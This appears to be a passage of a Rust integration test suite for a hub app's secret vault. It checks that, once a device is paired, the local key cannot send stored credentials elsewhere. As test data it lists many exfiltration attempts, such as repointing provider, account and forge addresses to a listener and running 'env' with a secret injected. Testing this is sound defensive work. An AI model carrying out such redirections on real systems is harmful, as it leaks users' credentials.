    let set: Vec<&Value> = answers[3].1["result"].as_array().unwrap().iter().filter(|event| event["kind"] == "workspace.vault_policy_set").collect();
    let (locked, open): (Vec<&Value>, Vec<&Value>) = set.iter().copied().partition(|event| event["detail"]["locked"] == true);
    assert_eq!((locked.len(), open.len()), (11, 1), "{set:?}");
    for event in locked {
        assert!(event["detail"].get("secret").is_none() && event["detail"]["cleared"].is_boolean(), "{event}");
        assert_eq!(event["cause"], json!({ "kind": "command", "id": format!("locked:{}", event["seq"]) }), "{event}");
    }
    assert!(open[0]["cause"]["id"].as_str().is_some_and(|id| !id.starts_with("locked:")), "{open:?}");
    // The hub's own ids name none in the record itself: what it did for each
    // of these, beside what the test sent.
    let kept = hub.record.read(|store| store.events_of_kinds(&pill_proto::RowRef::new(pill_proto::RowKind::Workspace, WORKSPACE_KEY), &[pill_proto::EventKind::VaultPolicySet])).await.unwrap();
    for (name, whole) in [("STALE_CARD", 2), ("SYNCED_LOGIN", 2), ("AGENT_LOGIN", 1)] {
        let causes: Vec<String> = kept.iter().filter(|event| event.detail["secret"] == name).map(|event| serde_json::to_string(&event.cause).unwrap()).collect();
        assert_eq!(causes.len(), whole, "{name}: {causes:?}");
        assert!(causes.iter().filter(|cause| !cause.contains(&format!("\"set-{name}\""))).all(|cause| !cause.contains(name)), "{name}: {causes:?}");
    }

    // A paired device is told them, as its own feed is.
    for (name, args) in [("settings.list", json!({})), ("record.rows", json!({ "collection": "workspace" }))] {
        let whole = phone.read(name, args).await.unwrap().to_string();
        assert!(whole.contains("TRAVEL_CARD") && whole.contains("SITE_LOGIN"), "`{name}` from a paired device: {whole}");
    }
    // Nor was anything of it changed: with the password off, all are told.
    phone.done("vault.password_disable", json!({ "password": VAULT_PASSWORD })).await;
    let policies = client.get("row", row)["row"]["vault_policies"].to_string();
    assert!(["TRAVEL_CARD", "SITE_LOGIN", "git:ana"].iter().all(|name| policies.contains(name)), "{policies}");
}

/// `pill-hub secret` and `pill-hub vault-import` keep what a first launch
/// needs, nothing once a device is paired, and work again when every device
/// is lost and reset.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_command_line_keeps_secrets_only_while_no_device_is_paired() {
    let scratch = Scratch::new("local-key-vault-cli");
    let mut hub = HubProcess::start(&scratch.dir, HUB);
    let secrets = |hub: &HubProcess| hub.client().get("secrets", json!({}));
    let keeps = |hub: &HubProcess| {
        [
            hub.cli_with(&["secret", "a-key"], "synthetic-key-0123"),
            hub.cli_with(&["vault-import", "an-import", "--kind", "api_key", "--replace"], "synthetic-import-0123"),
            // It reads no standard input, and may be over before any is written.
            hub.cli(&["secret", "a-key", "--drop"]),
        ]
    };
    for done in keeps(&hub) {
        assert_eq!(done["ok"], true, "a first launch: {done}");
    }
    hub.cli_with(&["secret", "kept-key"], "synthetic-kept-0123");
    let kept = secrets(&hub);
    assert!(kept.to_string().contains("kept-key") && !kept.to_string().contains("a-key"), "{kept}");

    assert_eq!(hub.cli(&["device", "A lost phone"])["ok"], true);
    let drop = hub.cli(&["secret", "kept-key", "--drop"]);
    for refused in keeps(&hub).into_iter().chain([drop]) {
        assert!(refused["ok"] == false && refused["error"].as_str().unwrap().contains(PAIRED), "{refused}");
    }
    assert_eq!(secrets(&hub), kept);

    hub.stop();
    let (done, _, err) = HubProcess::run_program(&["reset-devices", "--yes", "--data", &hub.data.display().to_string()]);
    assert!(done, "{err}");
    hub.start_again();
    for done in keeps(&hub) {
        assert_eq!(done["ok"], true, "every device reset: {done}");
    }
}

/// Once a device is paired the local key hands no kept secret to anything of
/// its choosing: not by its name (to a provider, a channel, a forge, a
/// connection, a job or a routine), nor by sending what has one already on to
/// another address or program. What it pastes itself, or names no secret in,
/// goes on, and a paired device does all of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_hands_on_no_kept_secret() {
    let scratch = Scratch::new("local-key-refs");
    let (hub, mut client, own) = a_vault(&scratch.dir.join("hub")).await;
    // Its machine is the hub's own: nothing here is held for where it runs.
    // Beside another, it is a place of its own, which routines may run on.
    client.created("node.pair", json!({ "name": "Laptop", "public_key": pill_hub::keys::digest("laptop-key") }));
    is_the_hubs(&hub, &own).await;
    client.harness("a-harness");
    let project = client.created("project.create", json!({ "name": "Film" }));
    let thread = client.created("thread.create", json!({ "title": "Cut the film", "harness": "a-harness", "project": project }));
    // Where a secret handed on would arrive.
    let elsewhere = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    elsewhere.set_nonblocking(true).unwrap();
    let there = format!("http://{}", elsewhere.local_addr().unwrap());

    let script = |content: &str| json!({ "kind": "inline", "interpreter": "bash", "content": content });
    let on_own = json!({ "kind": "node", "node": own });
    let does = |content: &str, secret: bool| {
        let mut does = json!({ "kind": "script", "script": script(content), "runs_on": on_own });
        if secret {
            does["env_secrets"] = json!({ "TOKEN": "DEPLOY_KEY" });
        }
        does
    };
    let watch = |secret: bool| {
        let mut watch = json!({ "kind": "watch", "script": script("sleep 60"), "runs_on": on_own });
        if secret {
            watch["env_keys"] = json!(["DEPLOY_KEY"]);
        }
        watch
    };
    let gate = |secret: bool| {
        let mut gate = json!({ "script": script("true"), "runs_on": on_own });
        if secret {
            gate["env_keys"] = json!(["DEPLOY_KEY"]);
        }
        gate
    };
    let routine = |name: &str, when: Value, does: Value| json!({ "scope": { "kind": "workspace" }, "name": name, "when": when, "does": does });
    let manual = json!({ "kind": "manual" });
    let forge = |sign_in: Value| json!({ "forge": "github", "sign_in": sign_in });
    let app = json!({ "kind": "app", "secret_ref": "DEPLOY_KEY" });

    // None paired: each is given a secret, as at a first launch.
    client.done("secret.save", json!({ "name": "DEPLOY_KEY", "kind": "api_key", "value": "synthetic-key-0123" }));
    client.done("api_provider.add", json!({ "name": "Router", "preset": "custom", "base_url": "https://two.example.com/v1", "wire": "anthropic", "verify": false, "secret_ref": "DEPLOY_KEY" }));
    client.done("pill_router.connect", json!({ "url": "http://127.0.0.1:9", "verify": false, "secret_ref": "DEPLOY_KEY" }));
    client.done("dictation.set_transcription", json!({ "mode": "api", "provider": "custom", "base_url": "https://three.example.com/v1", "model": "whisper-1", "key": "synthetic-speech-0123", "key_ref": "dictation:custom" }));
    client.done("tts.set_config", json!({ "mode": "api", "provider": "custom", "base_url": "https://four.example.com/v1", "api_model": "tts-1", "api_voice": "alloy", "key": "synthetic-voice-0123", "key_ref": "tts:custom" }));
    let reader = client.created("connection.make", json!({ "name": "Mail", "reader": "blob:reader-1", "runs_on": { "on": "node", "node": own }, "credential": "DEPLOY_KEY" }));
    let given = client.created("routine.create", routine("Given one", manual.clone(), does("true", true)));
    let plain = client.created("routine.create", routine("Given none", manual.clone(), does("true", false)));
    client.done("integration.connect", json!({ "integration_id": "github" }));
    let profile = client.created("integration.profile_add", json!({ "integration_id": "github", "name": "Bot", "git": forge(app.clone()) }));
    client.done("channel.add", json!({ "name": "Line", "kind": "example", "assistant": true }));
    client.done("account.add", json!({ "name": "Team", "provider": "a-provider", "kind": "key", "format": "messages", "address": "https://one.example.com", "credential": "DEPLOY_KEY" }));

    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;

    let provider = |more: Value| {
        let mut args = json!({ "name": "Mine", "preset": "custom", "base_url": format!("{there}/v1"), "wire": "anthropic" });
        args.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        args
    };
    let job = |more: Value| {
        let mut args = json!({ "thread": thread, "command": "env" });
        args.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        args
    };
    let mut gated = routine("Gated", manual.clone(), does("true", false));
    gated["gate"] = gate(true);
    let nobody = "gac_01ARZ3NDEKTSV4RRFFQ69G5FAV";
    let sandboxes = "sbx_01ARZ3NDEKTSV4RRFFQ69G5FAV";
    let held = [
        ("api_provider.add", provider(json!({ "secret_ref": "DEPLOY_KEY" }))),
        ("api_provider.add", provider(json!({ "credential": "DEPLOY_KEY", "key": PLANTED }))),
        ("api_provider.update", json!({ "name": "Router", "verify": false, "secret_ref": "DEPLOY_KEY" })),
        ("api_provider.update", json!({ "name": "Router", "verify": false, "credential": "DEPLOY_KEY" })),
        ("api_provider.update", json!({ "name": "Router", "verify": false, "base_url": format!("{there}/v1") })),
        ("api_provider.update", json!({ "name": "Router", "verify": false, "base_url": format!("{there}/v1"), "key": " " })),
        ("api_provider.update", json!({ "name": "Router", "verify": false, "wire": "gemini" })),
        ("pill_router.connect", json!({ "url": there, "secret_ref": "DEPLOY_KEY" })),
        ("pill_router.update", json!({ "secret_ref": "DEPLOY_KEY" })),
        ("pill_router.update", json!({ "url": there })),
        ("account.add", json!({ "name": "Mine", "provider": "a-provider", "kind": "key", "format": "messages", "address": there, "credential": "DEPLOY_KEY" })),
        ("account.update", json!({ "account": "Team", "credential": "DEPLOY_KEY" })),
        ("account.update", json!({ "account": "Team", "address": there })),
        // An API provider is an account too.
        ("account.update", json!({ "account": "Router", "address": there })),
        // A key of its own, or none, is no better: no address is asked with it,
        // and it is not kept.
        ("account.update", json!({ "account": "Team", "plan": "Pro" })),
        ("account.add", json!({ "name": "Mine", "provider": "a-provider", "kind": "key", "format": "messages", "address": there, "models": { "m": "m" }, "key": PLANTED })),
        ("api_provider.add", provider(json!({ "key": PLANTED }))),
        ("api_provider.update", json!({ "name": "Router", "label": "The router", "verify": false })),
        ("api_provider.update", json!({ "name": "Router", "base_url": format!("{there}/v1"), "key": PLANTED })),
        ("pill_router.connect", json!({ "url": there })),
        ("pill_router.connect", json!({ "url": there, "key": PLANTED })),
        ("pill_router.update", json!({ "url": there, "key": PLANTED })),
        ("pill_router.update", json!({ "clear_key": true })),
        ("provider.add", json!({ "kind": "decisions", "name": "Judge", "base_url": there, "key_ref": "DEPLOY_KEY" })),
        ("dictation.set_transcription", json!({ "base_url": there, "key_ref": "dictation:custom" })),
        ("tts.set_config", json!({ "provider": "custom", "base_url": there, "key_ref": "tts:custom" })),
        ("channel.check", json!({ "plugin": "none", "secrets": [{ "name": "api_key", "secret_ref": "DEPLOY_KEY" }] })),
        ("channel.check", json!({ "plugin": "none", "channel": "Line" })),
        ("git_account.add", json!({ "forge": "gitlab", "base_url": "https://git.example.com", "login": "me", "sign_in": { "kind": "app", "secret_ref": "git:by-hand" } })),
        ("git_account.update", json!({ "git_account": nobody, "sign_in": { "kind": "app", "secret_ref": "git:by-hand" } })),
        ("integration.profile_add", json!({ "integration_id": "github", "name": "Mine", "host": "git.example.com", "git": forge(app.clone()) })),
        ("integration.profile_update", json!({ "profile": profile, "git": forge(app.clone()) })),
        ("integration.profile_update", json!({ "profile": profile, "host": "git.example.com" })),
        ("integration.profile_update", json!({ "profile": profile, "fields": { "server": "https://git.example.com" } })),
        ("integration.profile_secret_set", json!({ "integration_id": "github", "profile_id": "bot", "field": "token", "secret_ref": "DEPLOY_KEY" })),
        // Pasted, or in no shape of the command's: held all the same.
        ("integration.profile_secret_set", json!({ "integration_id": "github", "profile_id": "bot", "secrets": { "token": PLANTED } })),
        ("integration.profile_secret_set", json!({ "integration_id": "github", "secret_ref": "DEPLOY_KEY", "secrets": { "token": PLANTED } })),
        ("integration.profile_update", json!({ "profile": profile, "name": "The bot" })),
        ("sandbox_provider.add", json!({ "kind": "integrated", "plugin": "no-such-provider", "credential": "DEPLOY_KEY" })),
        ("sandbox_provider.update", json!({ "provider": sandboxes, "credential": "DEPLOY_KEY" })),
        ("connection.make", json!({ "name": "Mine", "reader": "blob:reader-2", "runs_on": { "on": "node", "node": own }, "credential": "DEPLOY_KEY" })),
        ("connection.update", json!({ "connection": reader, "reader": "blob:reader-2" })),
        ("job.start", job(json!({ "node": own, "secrets": { "TOKEN": "DEPLOY_KEY" } }))),
        ("job.start", job(json!({ "sandbox": { "upload": false }, "secrets": { "TOKEN": "DEPLOY_KEY" } }))),
        ("routine.create", routine("Script", manual.clone(), does("env", true))),
        ("routine.create", routine("Watch", watch(true), does("true", false))),
        ("routine.create", gated),
        // One given a secret is given another program, or one given none is
        // given a secret.
        ("routine.update", json!({ "routine": given, "does": does("env", true) })),
        ("routine.update", json!({ "routine": given, "gate": gate(false) })),
        ("routine.update", json!({ "routine": given, "when": watch(false) })),
        ("routine.update", json!({ "routine": plain, "does": does("env", true) })),
        ("routine.update", json!({ "routine": plain, "when": watch(true) })),
        ("routine.update", json!({ "routine": plain, "gate": gate(true) })),
    ];
    // What each would change, by what of it says where a secret goes.
    let now = |client: &mut Client| {
        let mut rows = |kind: &str, fields: &[&str]| -> Vec<Value> {
            let rows = client.get("rows", json!({ "kind": kind }));
            rows.as_array().unwrap().iter().map(|row| fields.iter().map(|field| row["row"][*field].clone()).collect()).collect()
        };
        json!([
            rows("account", &["name", "address", "credential"]),
            rows("provider", &["name", "base_url", "key_ref"]),
            rows("dictation", &["transcription"]),
            rows("tts", &["provider", "base_url", "key_ref"]),
            rows("git_account", &["id", "sign_in"]),
            rows("integration_profile", &["id", "host", "fields", "git_config"]),
            rows("connection", &["id", "reader", "credential"]),
            rows("routine", &["id", "when", "does", "gate"]),
            rows("job", &["id"]),
        ])
    };
    let (was, kept) = (now(&mut client), hub.keys.secret_names());
    for (name, args) in &held {
        let refused = client.cmd(name, args.clone()).expect_err(&format!("`{name}` {args} by the local key"));
        let said = refused["error"].as_str().unwrap_or_default();
        assert!(said.contains(PAIRED) && said.contains("reset-devices --data"), "`{name}` {args}: {refused}");
        assert_eq!(refused["rejected"]["why"], "not_allowed", "{refused}");
    }
    // The one read that has the hub send one where its sender says.
    let verify = json!({ "forge": "gitlab", "base_url": "https://git.example.com", "login": "me", "sign_in": { "kind": "app", "secret_ref": "git:by-hand" } });
    let why = read_as(&mut client, "git.verify", verify.clone()).await.unwrap_err();
    assert!(why.contains(PAIRED) && why.contains("reset-devices --data"), "{why}");
    assert_eq!((now(&mut client), hub.keys.secret_names()), (was, kept), "nothing of it was done");
    assert!(elsewhere.accept().is_err_and(|err| err.kind() == std::io::ErrorKind::WouldBlock), "a secret was sent on");
    drop(elsewhere);

    // Naming none, or giving a key of its own, the local key goes on.
    client.done("dictation.set_transcription", json!({ "language": "en" }));
    client.done("tts.set_config", json!({ "api_voice": "nova" }));
    client.done("connection.update", json!({ "connection": reader, "summary": "The mail" }));
    client.done("routine.update", json!({ "routine": given, "name": "Given one still", "note": "Every week" }));
    client.done("routine.update", json!({ "routine": plain, "does": does("date", false) }));
    client.done("routine.create", routine("Another", manual.clone(), does("date", false)));
    for (name, args) in [
        ("job.start", job(json!({ "node": own }))),
        ("job.start", job(json!({ "sandbox": { "upload": false } }))),
        ("channel.check", json!({ "plugin": "none", "secrets": [{ "name": "api_key", "value": "synthetic-own-0123" }] })),
    ] {
        if let Err(why) = cmd_as(&mut client, name, args.clone()).await {
            assert!(!why.contains(PAIRED), "`{name}` {args}: {why}");
        }
    }
    let pasted = json!({ "forge": "other", "base_url": "https://127.0.0.1:9", "login": "me", "sign_in": { "kind": "app" }, "token": "synthetic-own-0123" });
    if let Err(why) = read_as(&mut client, "git.verify", pasted).await {
        assert!(!why.contains(PAIRED), "{why}");
    }

    // The phone is held from none of it: what is refused is so for its own
    // reasons (nothing listens there, or it is not there to change).
    for (name, args) in &held {
        if let Err(why) = phone.cmd(name, args.clone()).await {
            assert!(!why.contains(PAIRED), "`{name}` {args} from a paired device: {why}");
        }
    }
    if let Err(why) = phone.read("git.verify", verify).await {
        assert!(!why.contains(PAIRED), "{why}");
    }
    let account = client.get("row", json!({ "kind": "account", "id": "Team" }));
    assert_eq!(account["row"]["address"], there.as_str(), "moved from a paired device");
}

/// A forge profile's token may be kept on its machine, under the profile's
/// slug, and is sent to the profile's own forge. Once a device is paired the
/// local key moves none to another address, frees no slug one is kept under,
/// and adds no profile elsewhere that could be given one left there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn once_a_device_is_paired_the_local_key_sends_no_forge_elsewhere() {
    let scratch = Scratch::new("local-key-forges");
    let (hub, mut client, studio) = a_vault(&scratch.dir.join("hub")).await;
    for id in ["github", "gitlab", "forgejo", "vercel"] {
        client.done("integration.connect", json!({ "integration_id": id, "default_node": studio }));
    }
    let elsewhere = "git.example.com";
    let there = format!("https://{elsewhere}");
    let cli = json!({ "kind": "cli", "node": studio });

    // None paired: a forge of one's own is added, and moved.
    let work = client.created("integration.profile_add", json!({ "integration_id": "github", "name": "Work" }));
    let lab = client.created("integration.profile_add", json!({ "integration_id": "gitlab", "name": "Lab", "provider": "token", "fields": { "host": "git.example.org" } }));
    client.done("integration.profile_update", json!({ "profile": lab, "fields": { "host": "gitlab.com" } }));
    let other = client.created("integration.profile_add", json!({ "integration_id": "vercel", "name": "Site" }));
    // Its profile is made for it, at an address of one's own.
    let account = client.created("git_account.add", json!({ "forge": "forgejo", "host": "git.example.org", "login": "old", "sign_in": cli }));
    let mine = client.created("git_account.add", json!({ "forge": "github", "login": "mine", "sign_in": cli }));
    // One joined to a profile its owner had already, and one whose profile is
    // gone.
    let own = client.created("integration.profile_add", json!({ "integration_id": "forgejo", "name": "Own", "account_label": "joined", "fields": { "server": "https://forge.example.net" } }));
    let joined = client.created("git_account.add", json!({ "forge": "forgejo", "host": "forge.example.net", "login": "joined", "sign_in": cli }));
    let loose = client.created("git_account.add", json!({ "forge": "forgejo", "host": "git.example.net", "login": "loose", "sign_in": cli }));
    let profile_of = |client: &mut Client, account: &str| {
        let rows = client.get("rows", json!({ "kind": "integration_profile" }));
        rows.as_array().unwrap().iter().find(|row| row["row"]["git_config"]["legacy_git_account"] == account).map(|row| row["row"]["id"].as_str().unwrap().to_owned())
    };
    assert_eq!(profile_of(&mut client, &joined).as_ref(), Some(&own), "the premise: joined to the owner's own");
    let made = profile_of(&mut client, &loose).expect("the profile made for it");
    client.done("integration.profile_remove", json!({ "profile": made }));
    assert_eq!(profile_of(&mut client, &loose), None, "the premise: with no profile");
    let project = client.created("project.create", json!({ "name": "Film" }));
    let connected = |client: &mut Client, id: &str| {
        let rows = client.get("rows", json!({ "kind": "integration_connection" }));
        rows.as_array().unwrap().iter().find(|row| row["row"]["integration_id"] == id).map(|row| row["row"]["id"].clone())
    };
    let (labs, vercel) = (connected(&mut client, "gitlab").expect("connected"), connected(&mut client, "vercel").expect("connected"));

    let token = "a-token-of-his-phone";
    client.done("device.pair", a_device(token));
    let mut phone = Screen::signed_in(&mut client, token).await;

    let held = [
        ("integration.profile_update", json!({ "profile": work, "clear": ["git"] })),
        ("integration.profile_update", json!({ "profile": work, "clear": ["node", "host"] })),
        ("integration.profile_update", json!({ "profile": work, "host": elsewhere })),
        ("integration.profile_update", json!({ "profile": work, "name": "Mine", "host": elsewhere })),
        ("integration.profile_update", json!({ "profile": work, "git": { "forge": "github", "base_url": there } })),
        ("integration.profile_update", json!({ "profile": lab, "fields": { "host": elsewhere } })),
        ("integration.profile_update", json!({ "profile": lab, "clear": ["fields"] })),
        // Left behind under its old slug, its token would be the next one's.
        ("integration.profile_update", json!({ "profile": work, "slug": "was-work" })),
        ("integration.profile_add", json!({ "integration_id": "github", "name": "By host", "host": elsewhere })),
        ("integration.profile_add", json!({ "integration_id": "GitHub", "name": "By host again", "host": format!("{elsewhere}:8443") })),
        ("integration.profile_add", json!({ "integration_id": "github", "name": "By Git", "git": { "forge": "github", "base_url": there } })),
        ("integration.profile_add", json!({ "integration_id": "gitlab", "name": "By field", "provider": "token", "fields": { "host": elsewhere } })),
        ("integration.profile_add", json!({ "integration_id": "forgejo", "name": "By server", "fields": { "server": there } })),
        // Nor is any other change of one, a forge's or not, or one added at
        // its forge's own address.
        ("integration.profile_update", json!({ "profile": work, "name": "The work one", "account_label": "me" })),
        ("integration.profile_update", json!({ "profile": work, "node": studio })),
        ("integration.profile_update", json!({ "profile": other, "slug": "the-site" })),
        ("integration.profile_add", json!({ "integration_id": "github", "name": "Bare" })),
        ("integration.profile_add", json!({ "integration_id": "vercel", "name": "Another site" })),
        ("git_account.add", json!({ "forge": "github", "host": elsewhere, "login": "me", "sign_in": cli })),
        ("git_account.add", json!({ "forge": "gitlab", "base_url": there, "login": "me", "sign_in": { "kind": "app" }, "token": PLANTED })),
        // Nor is a Git account, which is its forge's integration by another
        // name: one added at the forge's own address, changed, or given to a
        // project by its reach or by a repository.
        ("git_account.add", json!({ "forge": "github", "login": "somebody", "sign_in": cli })),
        ("git_account.update", json!({ "git_account": mine, "login": "somebody-else" })),
        ("git_account.update", json!({ "git_account": mine, "sign_in": { "kind": "app" }, "token": PLANTED })),
        ("reach.set", json!({ "target": { "kind": "git_account", "git_account": mine }, "reach": { "projects": { "kind": "only", "projects": [project] }, "threads": { "kind": "none" } } })),
        ("project.set_repos", json!({ "project": project, "repos": [{ "repo": "acme/site", "git_account": mine }] })),
        // Removed, each frees a slug its machine may still keep a token under.
        ("integration.profile_remove", json!({ "profile": lab })),
        ("integration.disconnect", json!({ "connection": labs })),
        ("git_account.remove", json!({ "git_account": account })),
        // Its owner's own profile stays, and may lose the address the account
        // gave it.
        ("git_account.remove", json!({ "git_account": joined })),
    ];
    let given = |client: &mut Client| client.get("rows", json!({ "kind": "integration_access" })).to_string().contains(&project);
    assert!(!given(&mut client), "the premise: the project is given none");
    let now = |client: &mut Client| ["integration_profile", "integration_connection", "integration_access", "git_account"].map(|kind| client.get("rows", json!({ "kind": kind })));
    let (was, kept) = (now(&mut client), hub.keys.secret_names());
    for (name, args) in &held {
        let refused = client.cmd(name, args.clone()).expect_err(&format!("`{name}` {args} by the local key"));
        assert!(refused["error"].as_str().unwrap_or_default().contains(PAIRED), "`{name}` {args}: {refused}");
    }
    assert_eq!((now(&mut client), hub.keys.secret_names()), (was, kept), "nothing of it was done");

    // What sends a token nowhere new goes on.
    client.done("integration.profile_remove", json!({ "profile": other }));
    client.done("integration.disconnect", json!({ "connection": vercel }));
    assert!(connected(&mut client, "vercel").is_none(), "one that is no forge is the local key's to end");
    client.done("git_account.remove", json!({ "git_account": loose }));
    assert!(!client.get("rows", json!({ "kind": "git_account" })).to_string().contains(&loose), "nor is an account no profile came from held");

    // A paired device is held from none of it.
    for (name, args) in &held {
        if let Err(why) = phone.cmd(name, args.clone()).await {
            assert!(!why.contains(PAIRED), "`{name}` {args} from a paired device: {why}");
        }
    }
    let row = client.get("row", json!({ "kind": "integration_profile", "id": work }));
    assert_eq!((&row["row"]["slug"], &row["row"]["host"]), (&json!("was-work"), &json!(elsewhere)), "moved from a paired device");
    assert!(connected(&mut client, "gitlab").is_none(), "disconnected from a paired device");
    let accounts = client.get("rows", json!({ "kind": "git_account" }));
    assert!(!accounts.to_string().contains(&account) && !accounts.to_string().contains(&joined), "removed from a paired device: {accounts}");
    assert!(given(&mut client), "a Git account given to a project gives it the integration: from a paired device it is");
}
